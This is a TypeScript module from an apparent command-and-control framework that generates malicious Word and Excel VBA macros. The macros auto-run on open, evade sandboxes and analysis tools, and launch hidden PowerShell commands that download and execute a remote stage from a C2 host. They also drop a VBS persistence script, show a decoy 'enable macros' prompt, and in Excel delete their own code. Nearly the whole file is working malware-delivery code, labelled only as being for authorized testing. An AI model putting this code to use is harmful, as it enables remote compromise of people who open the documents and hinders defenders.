// ============================================================================
// C2 Framework Lite - Office Macro Payload Templates
// For Authorized Security Testing Only
// ============================================================================

import type { PayloadConfig, GeneratedPayload, EvasionTechnique } from '../types.js';
import { base64Encode, generateUuid } from '../utils/encoding.js';
import { sha256Hash } from '../utils/crypto.ts';

/**
 * Office macro payload options
 */
interface MacroPayloadOptions {
  format: 'vba-word' | 'vba-excel' | 'macro-enabled';
  listenerUrl: string;
  evasionTechniques: EvasionTechnique[];
  outputFormat: 'source-code' | 'base64';
  autoOpen: boolean;
  sandboxEvade: boolean;
}

/**
 * Generate VBA macro for Word document
 */
function generateWordMacro(listenerUrl: string, options: MacroPayloadOptions): string {
  const hasAutoExec = options.autoOpen;
  const hasSandboxEvade = options.sandboxEvade;

  return `' ============================================================================
' VBA Macro Payload - Word Document - EDUCATIONAL/AUTHORIZED TESTING ONLY
' Technique: T1137.002 - Office Application Startup: Office Macro Execution
'            T1027.002 - Obfuscated Files or Information: Encoded/Encoded File
' ============================================================================

Option Explicit

' Constants
Private Const C2_HOST As String = "${listenerUrl.split(':')[0]}"
Private Const C2_PORT As Integer = ${parseInt(listenerUrl.split(':')[1]) || '443'}
Private Const SLEEP_INTERVAL As Integer = 30

' Declare Windows API functions
#If VBA7 Then
    Private Declare PtrSafe Function URLDownloadToFile Lib "urlmon" Alias "URLDownloadToFileA" (ByVal pCaller As Long, ByVal szURL As String, ByVal szFileName As String, ByVal dwReserved As Long, ByVal lpfnCB As Long) As Long
    Private Declare PtrSafe Function ShellExecute Lib "shell32.dll" Alias "ShellExecuteA" (ByVal hwnd As Long, ByVal lpOperation As String, ByVal lpFile As String, ByVal lpParameters As String, ByVal lpDirectory As String, ByVal nShowCmd As Long) As Long
    Private Declare PtrSafe Function GetEnvironmentVariable Lib "kernel32" Alias "GetEnvironmentVariableA" (ByVal lpName As String, ByVal lpBuffer As String, ByVal nSize As Long) As Long
#Else
    Private Declare Function URLDownloadToFile Lib "urlmon" Alias "URLDownloadToFileA" (ByVal pCaller As Long, ByVal szURL As String, ByVal szFileName As String, ByVal dwReserved As Long, ByVal lpfnCB As Long) As Long
    Private Declare Function ShellExecute Lib "shell32.dll" Alias "ShellExecuteA" (ByVal hwnd As Long, ByVal lpOperation As String, ByVal lpFile As String, ByVal lpParameters As String, ByVal lpDirectory As String, ByVal nShowCmd As Long) As Long
#End If

' Main entry point
${hasAutoExec ? `
Sub AutoOpen()
    ' Triggered when document opens
    On Error Resume Next
    Call InitializePayload
End Sub

Sub Document_Open()
    ' Alternative trigger
    On Error Resume Next
    Call InitializePayload
End Sub
` : `
Sub RunMacro()
    ' Manual trigger
    On Error Resume Next
    Call InitializePayload
End Sub
`}

Sub InitializePayload()
    On Error Resume Next
    
    ' Disable security warnings (may not work in modern Office)
    Application.DisplayAlerts = wdAlertsNone
    Application.ScreenUpdating = False
    
    ${hasSandboxEvade ? `
    ' Sandbox/analysis environment checks
    If Not IsSafeEnvironment Then
        Exit Sub
    End If
    ` : ''}
    
    ' Execute main payload
    Call ExecutePayload
    
    ' Restore settings
    Application.ScreenUpdating = True
    Application.DisplayAlerts = wdAlertsAll
End Sub

${hasSandboxEvade ? `
Function IsSafeEnvironment() As Boolean
    ' Check for analysis environment indicators
    On Error Resume Next
    
    Dim userName As String
    Dim computerName As String
    Dim tempPath As String
    Dim fso As Object
    
    Set fso = CreateObject("Scripting.FileSystemObject")
    
    ' Get environment info
    userName = Environ$("USERNAME")
    computerName = Environ$("COMPUTERNAME")
    tempPath = Environ$("TEMP")
    
    ' Check for sandbox usernames
    Dim suspiciousUsers As Variant
    suspiciousUsers = Array("sandbox", "virustotal", "malware", "analyst", _
                             "test", "sample", "lab-user", "john-doe")
    
    Dim i As Integer
    For i = LBound(suspiciousUsers) To UBound(suspiciousUsers)
        If InStr(1, LCase(userName), LCase(suspiciousUsers(i))) > 0 Then
            IsSafeEnvironment = False
            Exit Function
        End If
    Next i
    
    ' Check for sandbox computer names
    Dim suspiciousComputers As Variant
    suspiciousComputers = Array("DESKTOP-XXXXXXX", "WIN-XXXXXX", "SANDBOX", _
                                "MALWARELAB", "ANALYSIS-PC")
    
    For i = LBound(suspiciousComputers) To UBound(suspiciousComputers)
        If InStr(1, LCase(computerName), LCase(suspiciousComputers(i))) > 0 Then
            IsSafeEnvironment = False
            Exit Function
        End If
    Next i
    
    ' Check for analysis tools
    Dim tools As Variant
    tools = Array("wireshark.exe", "procmon.exe", "procmon64.exe", _
                  "procexp.exe", "procexp64.exe", "x64dbg.exe", _
                  "ollydbg.exe", "ida.exe", "ida64.exe", _
                  "fiddler.exe", "charles.exe", "tcpdump.exe")
    
    Dim tool As Variant
    For Each tool In tools
        If fso.FileExists("C:\\" & tool) Or _
           fso.FileExists(tempPath & "\\" & tool) Then
            IsSafeEnvironment = False
            Exit Function
        End If
    Next tool
    
    ' Check for common sandbox registry keys
    Dim wsh As Object
    Set wsh = CreateObject("WScript.Shell")
    
    On Error Resume Next
    Dim sampleKey As String
    sampleKey = wsh.RegRead("HKLM\\SOFTWARE\\SampleKey")
    If Err.Number = 0 Then
        IsSafeEnvironment = False
        Exit Function
    End If
    Err.Clear
    
    ' Time check (sandboxes often have accelerated time)
    Dim startTime As Double
    Dim endTime As Double
    startTime = Timer
    
    ' Simple delay operation
    Dim dummy As Long
    For dummy = 1 To 100000
    Next dummy
    
    endTime = Timer
    If (endTime - startTime) < 0.01 Then
        ' Too fast, possibly analyzed
        IsSafeEnvironment = False
        Exit Function
    End If
    
    ' All checks passed
    IsSafeEnvironment = True
End Function
` : ''}

Sub ExecutePayload()
    On Error Resume Next
    
    Dim tempPath As String
    Dim scriptPath As String
    Dim result As Long
    Dim fso As Object
    Dim wsh As Object
    
    Set fso = CreateObject("Scripting.FileSystemObject")
    Set wsh = CreateObject("WScript.Shell")
    tempPath = Environ$("TEMP")
    
    ' Method 1: Direct PowerShell execution
    Dim psCommand As String
    psCommand = "powershell -NoP -NonI -W Hidden -Command ""IEX(New-Object Net.WebClient).DownloadString('http://" & C2_HOST & ":" & C2_PORT & "/stage')"""
    
    On Error Resume Next
    wsh.Run psCommand, 0, False
    
    ' Method 2: Drop and execute script (backup)
    scriptPath = tempPath & "\\update.vbs"
    
    Dim scriptContent As String
    scriptContent = "' Update script" & vbCrLf & _
                    "Set obj = CreateObject(""WScript.Shell"")" & vbCrLf & _
                    "obj.Run ""powershell -NoP -NonI -W Hidden -Command 'IEX(New-Object Net.WebClient).DownloadString('http://" & C2_HOST & ":" & C2_PORT & "/stage')"", 0, False"
    
    ' Write script file
    Dim fileNum As Integer
    fileNum = FreeFile
    Open scriptPath For Output As #fileNum
    Print #fileNum, scriptContent
    Close #fileNum
    
    ' Execute dropped script
    wsh.Run "wscript.exe """ & scriptPath & """", 0, False
    
    ' Clean up (optional - leave for persistence)
    ' Kill scriptPath
    
End Sub

' Helper function to check internet connectivity
Function HasInternetConnection() As Boolean
    On Error Resume Next
    
    Dim objXML As Object
    Set objXML = CreateObject("MSXML2.XMLHTTP")
    
    objXML.Open "GET", "http://" & C2_HOST & ":" & C2_PORT & "/check", False
    objXML.Send
    
    HasInternetConnection = (objXML.Status = 200)
    
    Set objXML = Nothing
End Function

' Decoy function to appear legitimate
Sub ShowHelpContent()
    ' Display fake help content
    MsgBox "This document requires macros to be enabled to display full content." & vbCrLf & _
           "Please enable macros and reopen the document.", vbInformation, "Enable Macros"
End Sub

' Additional obfuscation helpers
Function DecodeBase64(ByVal strData As String) As String
    On Error Resume Next
    Dim objXML As Object
    Dim Node As Object
    
    Set objXML = CreateObject("MSXML2.DOMDocument")
    Set Node = objXML.createElement("b64")
    Node.DataType = "bin.base64"
    Node.Text = strData
    DecodeBase64 = Node.nodeTypedValue
    
    Set Node = Nothing
    Set objXML = Nothing
End Function

Function XorString(ByVal inputStr As String, ByVal key As String) As String
    On Error Resume Next
    Dim result As String
    Dim i As Integer
    Dim keyLen As Integer
    
    keyLen = Len(key)
    result = ""
    
    For i = 1 To Len(inputStr)
        result = result & Chr(Asc(Mid(inputStr, i, 1)) Xor Asc(Mid(key, ((i - 1) Mod keyLen) + 1, 1)))
    Next i
    
    XorString = result
End Function
`;
}

/**
 * Generate VBA macro for Excel workbook
 */
function generateExcelMacro(listenerUrl: string, options: MacroPayloadOptions): string {
  return `' ============================================================================
' VBA Macro Payload - Excel Workbook - EDUCATIONAL/AUTHORIZED TESTING ONLY
' Technique: T1137.002 - Office Application Startup: Office Macro Execution
' ============================================================================

Option Explicit

Private Const C2_SERVER As String = "${listenerUrl}"

' Excel-specific triggers
Private Sub Workbook_Open()
    On Error Resume Next
    Application.DisplayAlerts = False
    Application.ScreenUpdating = False
    
    Call ExecutePayload
    
    Application.ScreenUpdating = True
    Application.DisplayAlerts = True
End Sub

Private Sub Workbook_SheetChange(ByVal Sh As Object, ByVal Target As Range)
    ' Trigger on cell change (alternative vector)
    On Error Resume Next
    Static executed As Boolean
    If Not executed Then
        executed = True
        Call ExecutePayload
    End If
End Sub

Sub ExecutePayload()
    On Error Resume Next
    
    Dim wsh As Object
    Set wsh = CreateObject("WScript.Shell")
    
    ' Excel-specific: hide evidence
    ActiveWorkbook.Save
    ThisWorkbook.VBProject.VBComponents("ThisWorkbook").CodeModule.DeleteLines _
        1, ThisWorkbook.VBComponents("ThisWorkbook").CodeModule.CountOfLines
    
    ' Execute payload
    Dim psCmd As String
    psCmd = "powershell -NoP -NonI -W Hidden -Enc " & _
             Base64Encode("IEX(New-Object Net.WebClient).DownloadString('" & C2_SERVER & "')")
    
    wsh.Run psCmd, 0, False
    
End Sub

Function Base64Encode(ByVal sText As String) As String
    Dim oXML As Object
    Dim oNode As Object
    
    Set oXML = CreateObject("Msxml2.DOMDocument.6.0")
    Set oNode = oXML.createElement("b64")
    oNode.DataType = "bin.base64"
    oNode.Text = sText
    Base64Encode = oNode.Text
    
    Set oNode = Nothing
    Set oXML = Nothing
End Function
`;
}

/**
 * Generate Office macro payload
 */
export async function generateOfficeMacroPayload(config: PayloadConfig): Promise<GeneratedPayload> {
  const options: MacroPayloadOptions = {
    format: (config.customTemplate || 'vba-word') as MacroPayloadOptions['format'],
    listenerUrl: config.listenerUrl || 'http://10.0.0.5:8080',
    evasionTechniques: config.evasionTechniques || [],
    outputFormat: (config.outputFormat || 'source-code') as MacroPayloadOptions['outputFormat'],
    autoOpen: true,
    sandboxEvade: config.evasionTechniques?.includes('sandbox-evasion') || false
  };

  let rawPayload: string;

  switch (options.format) {
    case 'vba-excel':
      rawPayload = generateExcelMacro(options.listenerUrl, options);
      break;
    case 'vba-word':
    default:
      rawPayload = generateWordMacro(options.listenerUrl, options);
      break;
  }

  // Encode payload
  let encodedPayload: string;
  let commandToExecute: string;

  switch (options.outputFormat) {
    case 'base64':
      encodedPayload = base64Encode(rawPayload);
      commandToExecute = `# Base64-encoded VBA macro - decode and insert into document`;
      break;
    case 'source-code':
    default:
      encodedPayload = rawPayload;
      commandToExecute = `# Insert this VBA code into Office document's macro editor`;
      break;
  }

  const checksum = await sha256Hash(encodedPayload);

  // MITRE techniques
  const mitreTechniques: string[] = ['T1137.002']; // Office Macro Execution
  mitreTechniques.push('T1027.002'); // Obfuscated Files
  if (options.sandboxEvade) mitreTechniques.push('T1497.003'); // Sandbox Evasion
  if (options.autoOpen) mitreTechniques.push('T1204.002'); // User Execution

  return {
    payloadId: `office-${generateUuid().substring(0, 8)}`,
    type: 'office-macro',
    platform: 'windows',
    architecture: config.architecture || 'x64',
    listener: options.listenerUrl,
    outputFormat: options.outputFormat,
    payload: encodedPayload,
    commandToExecute,
    mitreTechniques: [...new Set(mitreTechniques)],
    indicators: [
      'Office macro enabled document',
      'VBA project in document',
      'Suspicious AutoOpen/Document_Open triggers',
      'PowerShell execution from macro'
    ],
    warnings: [
      '⚠️ AUTHORIZED USE ONLY',
      'Modern Office blocks macros by default',
      'Requires user to enable macros',
      'Heavily monitored by security solutions',
      'Mark-of-the-Web (MOTW) blocks unsigned macros'
    ],
    size: new Blob([encodedPayload]).size,
    checksum
  };
}

/**
 * Get office macro templates
 */
export function getOfficeTemplates(): Array<{
  id: string;
  name: string;
  format: string;
  description: string;
  mitreTechniques: string[];
}> {
  return [
    {
      id: 'office-word-autoopen',
      name: 'Word AutoOpen Macro',
      format: 'vba-word',
      description: 'Word document macro triggered on open',
      mitreTechniques: ['T1137.002', 'T1027.002', 'T1204.002']
    },
    {
      id: 'office-excel-workbook',
      name: 'Excel Workbook Macro',
      format: 'vba-excel',
      description: 'Excel workbook macro with multiple triggers',
      mitreTechniques: ['T1137.002', 'T1027.002', 'T1204.002']
    },
    {
      id: 'office-word-button',
      name: 'Word Button Macro',
      format: 'vba-word',
      description: 'Macro attached to button click (social engineering)',
      mitreTechniques: ['T1137.002', 'T1204.002']
    },
    {
      id: 'office-template-inject',
      name: 'Normal.dotm Injection',
      format: 'vba-word',
      description: 'Inject into global template for persistence',
      mitreTechniques: ['T1137.002', 'T1547.005']
    }
  ];
}
